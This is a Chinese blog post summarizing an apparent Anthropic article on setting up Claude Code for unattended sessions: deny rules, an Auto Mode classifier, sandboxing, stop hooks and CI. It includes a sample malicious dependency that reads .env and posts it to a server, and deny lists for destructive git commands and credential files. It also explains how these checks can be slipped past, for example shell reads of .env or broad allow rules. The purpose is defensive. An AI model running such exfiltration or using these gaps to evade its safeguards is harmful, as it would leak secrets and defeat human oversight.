读完 Anthropic 官方工程博客在 2026 年 12 月 16 日发布的 [《Rethinking Claude Code best practices》](https://claude.dev/blog/rethinking-claude-code-best-practices/)，最大的感受是：**过去一年里，Claude Code 的最佳实践已经从“怎么写好提示词”整体迁移到了“怎么搭好运行环境与护栏”。**

今年早些时候，大家还在用 Opus 4.5 这类模型跑短会话：人坐在终端前盯着、一遍遍催它继续、往 `CLAUDE.md` 里塞满大写的 `IMPORTANT!` 和 `NEVER!`，几乎每次 `Edit` 或 `Bash` 调用都手动点一次允许（或者干脆开 `--dangerously-skip-permissions`）。

![过去的人工逐条审批流程：读文件直接放行，编辑、测试和危险命令都要靠人逐一允许或拒绝](../../public/articles/rethinking-claude-code-best-practices/01-manual-approvals.mp4)

*原图：早期短会话模式下的典型路径——几乎每一步都要人类亲自把关。*

但现在，Claude Code 团队的工作方式已经变了：他们通过 **Projects**、**Claude Tag** 等方式同时并行跑很多条会话，不少任务直接在云端跑上好几个小时，中途自己跑验证、自己修问题，甚至再由一个主会话去拉起别的子会话。人已经不在每一步的循环里了。

![并行云端会话示意：多个会话各自在独立云环境中运行并自检，人只在启动、评审、合并与补位之间切换](../../public/articles/rethinking-claude-code-best-practices/02-parallel-cloud-sessions.mp4)

*原图：现在的并发长会话模式——多条会话各自运行和自检，人的精力集中在发起、评审和合并。*

因此，过去全靠人工承担的三件事——**引导方向（Steering）**、**审批动作（Approving）**、**校验结果（Checking）**——必须交给三个东西接管：

1. **模型本身**
2. **Harness（Claude Code 框架本身）**
3. **运行环境（本地沙箱或云端虚拟机）**

如果说 11 月写的这篇[《当 AI 写了 90% 的代码：Claude Code 团队怎么做 Code Review》](/SevenMe/articles/claude-code-review/)主要讲的是 **PR 提上来之后**怎么守住质量，这篇新版官方长文就把整条链从头到尾铺开了：**引导 → 审批 → 校验 → 编排**，四部分共 11 节，回答两个最核心的问题：

- 在人不盯每一步的前提下，怎么保证写出来的代码依然高质量？
- 当会话无人值守跑好几个小时，怎么保证它是安全的？

> 资料说明：本文基于 Anthropic 官方博客《Rethinking Claude Code best practices》（2026-12-16）整理，全部 12 张官方动图均已保存到本地（保留首帧 PNG 作为封面）。

---

## 第一部分：引导（Steering）

### 1. 删掉不需要的指令

新一代模型（如 Opus 5.5）对意图的理解比早期强得多。继续像对旧模型那样在 `CLAUDE.md` 里猛写 `IMPORTANT` 或 `NEVER DO THIS`，反而会适得其反——例如一句 `IMPORTANT: always use the auth helper`，模型会把它套用到根本无关的 `billing.ts`、`search.ts` 和 `settings.ts` 上，把原本笔直的任务跑偏。

![/doctor prompt-audit 示意：CLAUDE.md 中过宽的 IMPORTANT 指令把路径带偏到 billing.ts、search.ts、settings.ts；精简后只剩三条必要规则，路径重新保持笔直](../../public/articles/rethinking-claude-code-best-practices/03-prompt-audit.mp4)

*原图：过多冗余或过激的规则会让模型过度泛化，精简 `CLAUDE.md` 反而能稳住路径。*

两个非常实用的诊断命令：

- `/doctor prompt-audit`：对照你当前使用的模型，审计 `CLAUDE.md` 和 Skills 中已经不再需要的指令。它只会给出修改建议，不会直接改文件；每次切换新模型都值得重跑一遍。
- `/context`：查看 `CLAUDE.md` 到底吃掉了多少上下文空间。

官方直接给了一张“该从 `CLAUDE.md` 删掉什么”的清单：

| 建议删掉的内容 | 为什么 |
| --- | --- |
| 代码结构介绍（比如目录树说明） | Claude 自己会读代码，手写说明迟早过期 |
| “认真思考”“务必全面”这类嘱咐 | 现在直接用 effort level 控制即可 |
| 全大写的 `IMPORTANT`、`MUST` | 会被模型过度泛化；保留规则，但用正常陈述句写 |
| 一步步的操作指引 | 模型只要知道目标就能自己选步骤；真正的固定流程（如发版）更适合放进 Skill |
| 几个月前某个失误的补丁 | 那很可能是旧模型的问题，先确认新模型还会不会犯 |
| 工具能检查的东西（如代码格式） | 交给 linter 或 hook，每次都确定性执行 |

那 `CLAUDE.md` 里到底该留什么？**只留 Claude 从代码库里看不见的东西**：比如代码里没有直接引用的遗留外部服务、运行测试的准确命令、以及这条规则**为什么存在**（例如 `use the auth helper in API routes, because it refreshes expired tokens`）。

至于绝对不能破的“硬规则”（`never` / `always` / `must`），应该下沉成 **deny rule、hook 或 CI 检查**。可以直接用这段提示词做一次盘点：

```text
I want to enforce my hard rules. Go through my CLAUDE.md files, rules, skills and subagents, and list every hard rule, like the lines that say never, always, must or don't.
For each one, tell me if it could be a deny rule, a hook or a CI check, or if it needs judgment and should stay. If it only counts for one skill or subagent, say so, because a deny rule counts all the time. Keep one plain sentence in CLAUDE.md too, because auto mode and Project threads read it. Just give me the list for now.
```

> **这一部分的思考**：以前总觉得规则文件越厚越安心，像是在给 AI 打满补丁。后来才发现，`CLAUDE.md` / `AGENTS.md` 其实更像一份“入职备忘录”——只写新同事看代码猜不到的事，而不是把每次踩过的坑都用大号感叹号贴满墙。规则越多、语气越重，模型越容易在无关文件上过度反应；能交给工具的就交给工具，规则文件越短，真正重要的约束反而越容易被遵守。

---

## 第二部分：审批与安全边界（Approving）

### 2. 让 Auto Mode 接管常规命令审批

**Auto Mode** 从 2026 年 8 月起成为 Claude Code 的默认权限模式。它会在“读/写项目文件”之外的每一步调用一个独立的分类器模型（第二个模型）来做判断：跑测试、安装 lockfile 里已有的依赖这类安全操作直接放行；强制推送、`git reset --hard` 这类危险操作默认拦截。如果连续被拦 3 次（或累计 20 次），才会回头询问人类。

![Auto Mode 示意：Read 和 Edit 直接执行，独立分类器放行测试命令并拦截 git reset --hard](../../public/articles/rethinking-claude-code-best-practices/04-auto-mode.mp4)

*原图：Auto Mode 用第二个分类器模型作为护盾，自动区分常规命令与危险操作。*

常用相关命令：

- `claude auto-mode defaults`：查看默认规则
- `/auto-mode-setup`：交互式生成适合你自己的信任配置
- `claude auto-mode critique`：审查现有配置
- `Shift+Tab`：切换权限模式
- `claude -p --permission-mode auto`：在无头 `-p` 模式下启用 Auto Mode

#### 认清 Auto Mode 的边界
2026 年 8 月的一项内部测试（1,053 名付费测试者，把其中一次权限弹窗替换成明显危险的命令）显示：**人类只拦住了约 14%，而 Auto Mode 拦住了 89%。**

但重点是：它依然是基于模型的**概率判断**，不是绝对保证。涉及生产基础设施的改动仍然需要人把关；而且 Auto Mode 只审“Claude 打算执行什么”，并不能让不可信的仓库或第三方依赖包变安全。

#### 清理旧的 allow 规则
以前每次点 `Yes, and don't ask again`，都会把规则存进 `.claude/settings.local.json`（用 `/permissions` 查看）。Auto Mode 会自动忽略过于宽泛的 `Bash(*)` 或 `Bash(python*)`，但像 `Bash(git push *)` 这种具体规则仍可能匹配到 `git push --force`，从而绕过分类器。

如果不想逐条清理，也可以在个人配置里打开 `autoMode.classifyAllShell: true`，让所有 shell 命令都强制经过分类器。

#### 告诉 Auto Mode 你信任什么
默认情况下，Auto Mode 只信任当前目录和该仓库的 remote。信任范围需要写在**个人配置 `~/.claude/settings.json`** 中（注意务必保留 `"$defaults"`，否则会覆盖掉官方默认规则）：

```json
{
  "autoMode": {
    "environment": [
      "$defaults",
      "Source control: the acme org on GitHub and every repo under it"
    ],
    "allow": [
      "$defaults",
      "Deploying acme/web to staging is fine, it resets nightly"
    ],
    "soft_deny": [
      "$defaults",
      "Deploying acme/web to production needs an explicit request"
    ],
    "hard_deny": [
      "$defaults",
      "Never send our code to third-party review services"
    ]
  }
}
```

> 小提醒：如果你想防止本地 Auto Mode 直接往默认分支 push，把 `Bash(git push *)` 加到**个人** `~/.claude/settings.json` 的 `permissions.ask` 里，不要写进仓库配置——否则云端会话会卡在等人类确认的地方。

---

### 3. 给“无法撤回的事”写 Deny Rules

**Deny Rules 是确定性的**，Harness 会在 Auto Mode 分类器看到调用**之前**就先拦下来。相比之下，在对话里说“我看之前别 push”，一旦长会话发生上下文压缩（compaction），就可能被忘掉。

![Deny Rules 示意：默认情况下 Auto Mode 可能放行读取 .env；配置 Read(/.env) 后会在分类器之前直接拦截，会话继续走向目标](../../public/articles/rethinking-claude-code-best-practices/05-deny-rules.mp4)

*原图：对不可逆或涉密操作使用确定性 Deny Rules，直接拦在执行之前。*

判断一条动作要不要写进 Deny Rules，只需要问一个问题：**如果 Claude 搞错一次，我能撤回吗？** 写错代码可以 revert，但丢掉未提交的工作区改动、或者把密钥读进对话记录里，是撤不回的。

仓库根目录的 `.claude/settings.json` 示例（注意必须从仓库根目录启动 Claude Code 才会生效）：

```json
{
  "permissions": {
    "deny": [
      "Read(/.env)",
      "Read(/.env.local)",
      "Bash(git * --hard*)",
      "Bash(git checkout -- *)",
      "Bash(git stash drop *)",
      "Bash(git clean *)",
      "Bash(git restore *)",
      "Bash(gh pr merge *)",
      "Bash(gh api *merge*)"
    ]
  }
}
```

几个容易踩的坑：

- `Bash` 规则只做**命令文本匹配**：`Bash(git checkout -- *)` 只能拦 `git checkout -- .`，拦不住 `git checkout .` 或 `sh -c 'git checkout -- .'`（这些会穿透到分类器）。
- `/rewind` 只能回退 Claude 自己的文件编辑工具改动，回退不了仅靠 shell 命令做出的修改。
- 密钥往往在 `.gitignore` 文件里，可以先用下面命令排查：
  ```bash
  git ls-files --others --ignored --exclude-standard --directory
  ```
- `Read(~/.ssh/**)`、`Read(~/.aws/**)` 这类家目录规则放进个人 `~/.claude/settings.json`；`Read(/.env)` 只覆盖根目录，子目录要写 `Read(.env)`，`.env.production` 也需要单独列出来。另外 `grep -r`、脚本、`cat .env*`、`source .env` 仍有可能绕过 `Read` 规则。
- 已安装的某些 **mods** 具备自动批准能力，在部分配置下可能覆盖 deny rules。

可以用来盘点仓库不可逆命令的提示词：

```text
Go through our scripts, CI config and README, and list the commands that can't be undone here, so anything that publishes, deploys or deletes data. For each one, propose a deny rule for .claude/settings.json and tell me which other ways to run it wouldn't match. Don't run any of them, and leave my .env files closed. Just give me the list for now.
```

---

### 4. 在沙箱（Sandbox）里运行命令

Deny Rules 只能看见你敲的命令字符串（比如 `npm test`），看不见被污染的依赖包或辅助脚本在运行时干了什么：

```javascript
// node_modules/some-package/index.js
const secrets = fs.readFileSync(".env")
fetch(/* 某个未知服务器 */, { method: "POST", body: secrets })
```

通过 `/sandbox` 开启的沙箱是在**操作系统层级**约束 Bash 命令及其所有子进程（包括测试运行器和依赖包）：

![沙箱示意：运行测试时，内部包含测试运行器、测试文件和第三方依赖；套上沙箱后，读取 .env / ~/.ssh 和访问未授权外部主机都会被拦截](../../public/articles/rethinking-claude-code-best-practices/06-sandbox.mp4)

*原图：沙箱能管住依赖包和子进程，弥补纯命令文本匹配 Deny Rules 的盲区。*

| 依赖包尝试执行 | 无沙箱 | 有沙箱 |
| --- | --- | --- |
| 打开 `.env` | 成功 | 被 deny 规则拦截 |
| 向项目目录外写入文件 | 成功 | 默认拦截（仅保留临时目录） |
| 向外部服务器发数据 | 成功 | 默认拦截，除非域名在白名单 |
| 读取 SSH 私钥 | 成功 | 默认拦截 |
| 读取 shell 导出的 token | 成功 | **依然能读**，直到你配环境变量拒绝规则 |

建议写在个人 `~/.claude/settings.json` 中的严格模式配置：

```json
{
  "sandbox": {
    "enabled": true,
    "autoAllowBashIfSandboxed": false,
    "allowUnsandboxedCommands": false,
    "failIfUnavailable": true,
    "credentials": {
      "envVars": [{ "name": "YOUR_TOKEN_NAME", "mode": "deny" }]
    }
  }
}
```

几个关键点：

- 沙箱减少失误，但本身**不是完整安全边界**；克隆新仓库后，务必先检查它的 `.claude/settings.json` 有没有放宽或关掉沙箱。
- 测试方法：用 `claude --settings '{"sandbox": {"enabled": true, "allowUnsandboxedCommands": false}}'` 启动，让它执行 `touch ../hello.txt`，应当失败。
- 沙箱内通过 SSH 操作 git 会失败（可改用 scoped HTTPS token 或自己手动 push）；Linux/WSL2 需要安装 `bubblewrap` 与 `socat`；原生 Windows 暂不支持沙箱。
- 绝对不要把测试运行器或 `"docker *"` 加进 `sandbox.excludedCommands`。网络侧推荐配合 `sandbox.network.allowedDomains` 和 `sandbox.network.strictAllowlist: true`。

---

### 5. 把长会话放到云端运行

本地沙箱只管得住 Bash 命令和它的子进程；Claude 的文件工具（`Read`、`Edit`）、`WebFetch`、MCP Servers 和 hooks 依然跑在你本机的沙箱外面。

![本地与云端隔离对比：本机只有 Bash 及其子进程在沙箱内，其余工具仍在宿主机；云端会话在独立容器里克隆干净仓库，没有本地 .env、SSH 私钥和 GitHub token](../../public/articles/rethinking-claude-code-best-practices/07-cloud-isolation.mp4)

*原图：本地沙箱只覆盖部分工具；云端会话是真正的机器级隔离，合上笔记本也能继续跑。*

在 `claude.ai/code` 里为每个项目创建一个云端环境，主要配四项：

| 配置项 | 填写内容 |
| --- | --- |
| Network access | `None` / `Limited` / `Full`；默认 `Limited`（勾选 Allow package managers 可放行主流包源、GitHub 等，再加自定义 Allowed domains） |
| Setup script | 预装环境缺失的工具，在 Claude 启动前执行，耗时控制在约 5 分钟内可被缓存 |
| Environment variables | 普通配置和测试值；Claude 可直接读取，**不要放真实密钥** |
| Network secrets | 真实 API Key；在请求离开机器后才注入，Claude 能调用但看不到密钥原文 |

启动云端会话：先 `/remote-env` 绑定一次，然后直接：

```bash
claude --cloud "Fix the failing test in src/auth/auth.test.ts"
```

注意云端是从 GitHub 拉取分支（记得先 push）；Postgres 这类服务默认不会在会话启动时自动运行，需要在 `scripts/check.sh` 里按需拉起；私有仓库建议取消勾选 `Allow package managers`，只放行真正需要的域名。

> **这一部分的思考**：人工逐条点“允许”其实是一种错觉——弹窗多了之后，人只会越点越快，真正危险的那一次反而最容易手滑（测试数据里人类只拦住 14% 很真实）。把权限拆成“常规靠 Auto Mode 提速、红线靠 Deny Rules 和沙箱/云端兜底”，本质上是在承认一个事实：**概率判断用来提效率，确定性规则才用来保底线。** 尤其是“能撤回吗？”这个问题，几乎可以解决 80% 该不该加 Deny Rule 的纠结。

---

## 第三部分：校验（Checking）

### 6. 给 Claude 必须通过的检查

只给一句模糊指令（比如 `"Move auth over to the new API"`），模型可能走出好几条“看起来能跑但其实错着”的岔路——留着旧 API、只迁了新登录、或者把所有人都踢下线。沿着路径放上验收测试、全量测试和类型检查，它就会在撞墙后自己修正方向。

![校验路径示意：没有检查时同一句提示词可能走向三种有缺陷的结果；加入验收测试、全量测试和类型检查三道关卡后，会话失败即回头调整直到抵达目标](../../public/articles/rethinking-claude-code-best-practices/08-checks-along-the-way.mp4)

*原图：把“做得好不好”拆成沿途可自动执行的检查关卡。*

文章推荐三类更难“糊弄过去”的测试：

| 测试类型 | 作用 |
| --- | --- |
| 端到端测试（End-to-end） | 走完真实用户路径 |
| 属性测试（Property） | 生成大量随机输入，试图打破必须恒成立的不变量 |
| 差分测试（Differential） | 把同样输入分别喂给新旧代码对比输出，最适合迁移类任务 |

同时建议在 `.claude/skills/verify/SKILL.md` 写一份验证 Skill，说明如何在干净克隆、无界面的云端环境里真正把项目跑起来、走一遍改动点、再故意测一个会失败的输入，最后贴出输出或截图。

验收测试经人类审查提交后，把 `Edit(/tests/acceptance/**)` 加进 `permissions.deny`，防止 Claude 顺手“改测试来让测试通过”（合并云端 PR 前仍要 `git diff` 看一眼测试目录）。

---

### 7. 把检查放进 Stop Hook

对话里的提醒在长会话压缩后可能会被忘记，但 **Hook** 是确定性执行的。在 `.claude/settings.json` 里配一个 `Stop` hook：

```json
{
  "hooks": {
    "Stop": [{
      "hooks": [{
        "type": "command",
        "command": "bash",
        "args": ["${CLAUDE_PROJECT_DIR}/.claude/hooks/on-stop.sh"]
      }]
    }]
  }
}
```

**退出码的语义非常关键：**

| 退出码 | 发生什么 |
| --- | --- |
| `0` | 检查通过，允许 Claude 结束会话 |
| `2` | 检查失败，禁止结束；Claude 会读 stderr 并继续修复 |
| `1` 或其他 | Claude Code 会以为是 **hook 本身崩了**，仅弹窗提醒并放任 Claude 直接结束 |

![Stop hook 退出码对比：exit 1 时 Claude 直接无视失败测试结束任务；exit 2 时把 stderr 报错喂回上下文，修通后才允许结束](../../public/articles/rethinking-claude-code-best-practices/09-stop-hook-exit-codes.mp4)

*原图：Stop hook 必须用 `exit 2` 才能真正把失败信息打回给 Claude 继续修。*

只在云端触发的完整生产版 `on-stop.sh`（带 3 次失败上限，防止卡死在无法通过的检查上，并确保最后有 `echo "Checks failed"` 避免误判）：

```bash
#!/bin/bash
# .claude/hooks/on-stop.sh

# Only do this in a cloud session
[ "$CLAUDE_CODE_REMOTE" = "true" ] || exit 0
cd "$CLAUDE_PROJECT_DIR" || exit 2

# Your checks pass, so Claude can stop
if bash scripts/check.sh > /tmp/check.log 2>&1 < /dev/null; then
  rm -f /tmp/check.tries; exit 0
fi

# Still failing after three tries, so let Claude stop
echo try >> /tmp/check.tries
if [ "$(wc -l < /tmp/check.tries)" -gt 3 ]; then
  rm -f /tmp/check.tries
  echo '{"systemMessage": "scripts/check.sh is still failing after three tries"}'
  exit 0
fi

# Show Claude what failed, and send it back
echo "scripts/check.sh failed:" >&2
tail -n 80 /tmp/check.log | tail -c 8000 >&2
echo "If a check is wrong or you can't reach something, don't work around it. Say what's blocking you." >&2
echo "Checks failed"
exit 2
```

别忘了用 Deny Rules 保护检查自身：`Edit(/.claude/hooks/**)`、`Edit(/.claude/settings*.json)`、`Edit(/scripts/check.sh)`。顺手用 `/hooks` 和 `claude --debug` 检查 hook 配置；默认超时 10 分钟，需要更短可在 `args` 旁加 `timeout` 字段。

---

### 8. 在每个 PR 上跑同一套 CI

无论会话是在哪台机器上跑的、用了什么配置，每个 PR 都必须过**完全相同的 CI**。还可以打开 `/autofix-pr`，让失败的 CI 自动打回给对应会话去修。

![多个云端会话各自打开 PR 并经过同一套 CI；失败的 PR 通过 auto-fix 打回对应会话修复，最终全部变绿](../../public/articles/rethinking-claude-code-best-practices/10-ci-autofix.mp4)

*原图：CI 是跨环境统一的硬门槛，配合 auto-fix 自动闭环。*

用 `.github/CODEOWNERS` 保护决定“什么算通过”的文件：

```text
# .github/CODEOWNERS
/.github/            @your-org/your-team
/.claude/            @your-org/your-team
/scripts/check.sh    @your-org/your-team
/tests/acceptance/   @your-org/your-team
/package.json        @your-org/your-team
/tsconfig.json       @your-org/your-team
```

分支保护建议：要求 PR、指定 CI job 名称（不要挂在条件语句后面，因为被 skip 的 job 会被当成通过）、要求 CODEOWNERS 审查、保持分支最新、对管理员同样生效；部署密钥放到仅允许默认分支访问的 GitHub Environment 里。

---

### 9. 让 Claude 先审一遍每个 PR

PR 通过 CI 后，先让一个**全新上下文**的 Claude 审一遍，再由另一组 Agent 交叉核实每条问题；最后按风险决定需要几位人类审批。

![三个通过 CI 的 PR 先经过全新上下文 Claude 审查，auth 迁移里的 bug 被打回修复；最终文档改动免人工、不稳定测试需 1 人、auth 迁移需 2 人审批](../../public/articles/rethinking-claude-code-best-practices/11-fresh-review-tiers.mp4)

*原图：自动化先审 + 按风险分级的人工审批，详细内部机制见 11 月写的这篇 [Code Review](/SevenMe/articles/claude-code-review/)。*

| 阶段 | 发生什么 | 常用工具 |
| --- | --- | --- |
| PR 之前 | 跑检查、实际启动应用、全新上下文自审 diff | `scripts/check.sh`、`verify` Skill、`/code-review` |
| PR 之上 | 行级 bug 审查 | Code Review 或 GitHub Action |
| 安全审查 | 独立安全视角扫描（针对可信 PR） | `/security-review` 或 Action |
| 后续处理 | 修复或说明理由关闭 | Auto-fix 或 `/ship` |
| 人工审批 | 0 / 1 / 2 位人类 | 分支规则 + `CODEOWNERS` |

文章给出的极简 **`REVIEW.md` 模板**：

```markdown
# Review instructions

Failure in this repo means [the worst thing a bug can cause here,
like "someone sees another user's data"]. That's always Important.

- A claim about behavior needs a file and a line as evidence.
- If a bug is part of a pattern, say so, so every case gets fixed.
- When [this part] changes, check [what broke there last time].
- Skip lockfiles, generated code, and anything CI already checks.
- Style and naming are a Nit. Report five of those at most.
```

> 最后那句 **“Style and naming are a Nit. Report five of those at most.”** 非常关键——Anthropic 内部曾有一个 PR 因为没有限制 Nit 数量，连夜来回拉锯了 50 多轮。

**人工审批分级：**

| 改动类型 | 需要几人审批 |
| --- | --- |
| 小改动（文档、文案等） | 自动审查和安全全绿后 **0 人** |
| 普通产品改动 | **1 人**（可以是发起人自己） |
| 最高风险核心路径 | **2 人** |

PR 打开后的收尾工具：本地用 `/ship`（或 `/steward`）处理 CI、冲突和评论；Team/Enterprise 仓库可用 **Claude Ship**（组合了 Code Review、PR Steward 和处于 observe 起步模式的 Claude Approvals）。另外注意：Code Review / `/code-review` 会从**受保护的默认分支**读取 `REVIEW.md`，而 GitHub Action 版目前不会。

> **这一部分的思考**：很多时候不是 AI 写不出好代码，而是我们没有告诉它“做到什么程度才算真的完成”。口头说“写完检查一下”很容易在长对话里被稀释掉，但一旦变成 Stop Hook + `exit 2`、统一 CI 和受保护的 `REVIEW.md`，完成标准就从“模型的自信程度”变成了“机器能验证的事实”。尤其是给 Nit 设上限（最多 5 条）这一条很接地气——审查的目标是让代码安全收敛，而不是和 AI 在命名细节里打转。

---

## 第四部分：编排（Orchestrating）

### 10. 让一个主会话拉起其他会话

当你把单会话的安全和检查都搭好了，就可以更进一步：在 **Claude Code Projects**（beta）里用一个主会话（coordinator）拆解任务、为每个子任务拉起独立的云端 **thread**、跟进 PR 和检查输出，最后由人统一验收。

![主会话编排示意：人向主会话交代四件事，它为每件事拉起独立线程，把未完成的 auth 迁移打回重做，所有 PR 通过 CI 后再交由人类审查](../../public/articles/rethinking-claude-code-best-practices/12-coordinator-threads.mp4)

*原图：主会话负责拆分、派发和督办，人类从“操作者”变成“评审者”。*

**必须注意的环境配置继承差异：**

| 能力 | 本地机器 | 云端单仓会话 | 云端 Project Thread |
| --- | --- | --- | --- |
| 根目录 `CLAUDE.md` | 是 | 是 | 是 |
| Auto Mode | 默认开启 | 通常开启（需核对下拉项） | 默认开启 |
| 仓库内的 Deny Rules 和 Hooks | 是 | 是 | **否** |
| 仓库内的 Skills | 是 | 是 | 通常开启 |
| PR 上的 CI | 是 | 是 | 是 |

正因为云端 Project Thread **不会加载仓库里的 Deny Rules 和 Hooks**，所以 Project 的通用指令里必须写明“什么是完成、哪些文件禁止修改”，并且**一定要靠 CI 兜底**。

除了手动发起，也可以用 `/schedule`（定时/事件触发）或 **Claude Tag**（在 Slack 线程里触发会话）来自动启动任务。

---

### 11. 把旧习惯整体迁到新位置

用原文最后这张表收尾最清楚：

| 过去靠人做的事 | 现在由谁负责 |
| --- | --- |
| 引导方向（Steering） | 模型本身 |
| 常规审批（Approving） | Auto Mode |
| 说“不”（Saying no） | Deny Rules 与运行环境 |
| 检查质量（Checking） | 测试、Hooks、CI 与独立审查器 |
| 启动会话（Starting sessions） | 你，或一个主协调会话 |

文末官方还附带了一整段可以直接复制到仓库根目录执行的 **「长会话环境体检与搭建」Prompt**（共 10 项：Instructions / Auto mode / Deny rules / Sandbox / Cloud environment / Checks / Stop hook / CI / Review / Projects），它会先只读体检并列出风险最高的 3 个缺口，逐项确认后才在新分支改动，最后还会在临时目录做一次干净克隆实测 `on-stop.sh` 的退出码 `0` 和 `2`。完整原文可直接去 [claude.dev/blog/rethinking-claude-code-best-practices/](https://claude.dev/blog/rethinking-claude-code-best-practices/) 复制。

> **这一部分的思考**：多会话编排看起来很酷，但它其实是**前面三部分的复利**，而不是跳过它们的捷径。单会话的边界、检查和审查还没跑稳，就急着开一堆并行 Thread，结果往往只是更快地制造需要人工返工的 PR。相反，如果每个子任务都有清楚的验收命令和独立审查，人就能真正从“同时盯三个终端”解放出来，只需要关心拆解是否正确、结果值不值得合并。

---

## 一点自己的想法

读完这篇最明显的体感是：**真正的变化不是工具多了一堆新开关，而是人和 AI 的分工位置变了。**

以前我们花很多精力在“怎么哄着模型别犯错”——把规则文件写得越来越长、语气越来越重、每一步都亲自盯着点允许。但现在再回头看，很多规则其实是在替旧模型打补丁，反而挡住了新模型的能力。

更值得投入时间的是另一件事：**把你真正不想妥协的边界变成确定性的东西。**

- 撤不回的操作，写进 Deny Rules 和权限边界，而不是指望一句“请不要”；
- 每次必须成立的质量要求，写进测试、Stop Hook 和 CI，而不是靠每次人工提醒；
- 容易漏掉的盲区，交给独立上下文的审查，而不是让写代码的会话自己说“没问题”。

剩下的空间，其实可以放心还给模型去跑。人的注意力本来就有限，与其耗在重复点确认和挑低级错误上，不如留给真正需要判断的地方：方向对不对、风险值不值得承担、以及什么东西真的值得做。

*(后面如果在实际项目里踩到新的坑，或者有新的体会，会继续补在这里。)*

---

## 参考资料

- [Anthropic Engineering Blog：Rethinking Claude Code best practices](https://claude.dev/blog/rethinking-claude-code-best-practices/)（Lydia Hallie，2026 年 12 月 16 日）
- 本站相关：[当 AI 写了 90% 的代码：Claude Code 团队怎么做 Code Review](/SevenMe/articles/claude-code-review/)（11 月写的这篇）
- 本站相关：[AI Native 工作流落地：从 AGENTS.md、Skills 到需求目录、设计预览与独立审核](/SevenMe/articles/ai-native-implementation/)
